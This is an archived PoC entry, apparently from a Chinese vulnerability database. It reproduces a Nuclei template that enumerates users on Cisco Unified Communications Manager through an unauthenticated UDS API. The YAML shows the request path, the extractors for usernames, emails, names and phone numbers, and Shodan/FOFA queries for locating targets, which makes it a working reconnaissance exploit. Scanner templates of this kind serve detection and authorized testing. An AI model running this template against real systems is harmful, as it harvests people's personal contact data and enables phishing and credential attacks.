---
title: 'cucm-username-enumeration: Cisco Unified Communications Manager - User Enumeration'
cve: ''
severity: 中危
type: ''
vendor: cisco
product: Cisco Unified Call Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cucm-username-enumeration.yaml
biupoc_url: https://poc.biu.life/ti/Fwf-OkxhBx4Hs0Igm_EIqjvtVb7AI2AIYk_Loe5w185kdh6AuGHC9Z67JMhc23Igwl2yippntrVPMSSW0Xa6JMk_d-pbCR0festtH_ASRNgQP8ZgvLYqEZMdvisD
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cucm-username-enumeration.yaml
- https://www.n00py.io/2022/01/unauthenticated-dumping-of-usernames-via-cisco-unified-call-manager-cucm/
- https://github.com/n00py/CUCMe
- https://s4e.io/tools/cisco-unified-call-manager-username-enumeration-vulnerability-detection-scanner
- https://github.com/Bond-o/vnum
- https://www.cisco.com/c/en/us/support/docs/csa/Cisco-SA-20141119-CVE-2014-8000.html
- https://developer.cisco.com/docs/user-data-services/
---

# cucm-username-enumeration: Cisco Unified Communications Manager - User Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Fwf-OkxhBx4Hs0Igm_EIqjvtVb7AI2AIYk_Loe5w185kdh6AuGHC9Z67JMhc23Igwl2yippntrVPMSSW0Xa6JMk_d-pbCR0festtH_ASRNgQP8ZgvLYqEZMdvisD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Cisco Unified Call Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cisco Unified Call Manager is vulnerable to username enumeration. This template enumerates valid usernames and emails from the Cisco UCM UDS API.

## PoC

```yaml
id: cucm-username-enumeration

info:
  name: Cisco Unified Communications Manager - User Enumeration
  author: manasmbellani,Morgan Robertson
  severity: medium
  description: Cisco Unified Call Manager is vulnerable to username enumeration. This template enumerates valid usernames and emails from the Cisco UCM UDS API.
  remediation: To mitigate this, enable Contact Search Authentication.
  reference:
    - https://developer.cisco.com/site/user-data-services/develop-and-test/api-reference/#users
    - https://www.n00py.io/2022/01/unauthenticated-dumping-of-usernames-via-cisco-unified-call-manager-cucm/
  metadata:
    verified: true
    product: unified_communications_manager
    vendor: cisco
    shodan-query: html:"/ucmuser/"
    fofa-query: title="Unified Communications Self Care Portal"
  tags: cisco,ucm,enum,users,xml,cucm,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cucm-uds/users"

    headers:
      Accept: application/xml

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - '<users'
          - '<userName>'
          - '<lastName>'
          - '<phoneNumber>'
        condition: and

      - type: dsl
        dsl:
          - contains(tolower(content_type), 'application/xml')
          - contains(tolower(content_type), 'text/xml')
        condition: or

    extractors:
      - type: xpath
        name: usernames
        xpath:
          - "/users/user/userName"

      - type: xpath
        name: emails
        xpath:
          - "/users/user/email"

      - type: xpath
        name: full_names
        xpath:
          - "concat(/users/user/firstName, ' ', /users/user/lastName)"

      - type: xpath
        name: phone_numbers
        xpath:
          - "/users/user/phoneNumber"

      - type: xpath
        name: mobile_numbers
        xpath:
          - "/users/user/mobileNumber"
# digest: 4a0a0047304502203e3f682fcf221ab03661942723f38a45ff8430a566bc8e663630b6509b5a53a5022100c375c2a204758b351ba684c82e8a3cc05a1c1c542b56a5dc230e81d065598dd7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cucm-username-enumeration-cisco-unified-communications-manager-user-enumeration.yaml`](../../pocs/2025/2025_cucm-username-enumeration-cisco-unified-communications-manager-user-enumeration.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cucm-username-enumeration.yaml
- https://www.n00py.io/2022/01/unauthenticated-dumping-of-usernames-via-cisco-unified-call-manager-cucm/
- https://github.com/n00py/CUCMe
- https://s4e.io/tools/cisco-unified-call-manager-username-enumeration-vulnerability-detection-scanner
- https://github.com/Bond-o/vnum
- https://www.cisco.com/c/en/us/support/docs/csa/Cisco-SA-20141119-CVE-2014-8000.html
- https://developer.cisco.com/docs/user-data-services/
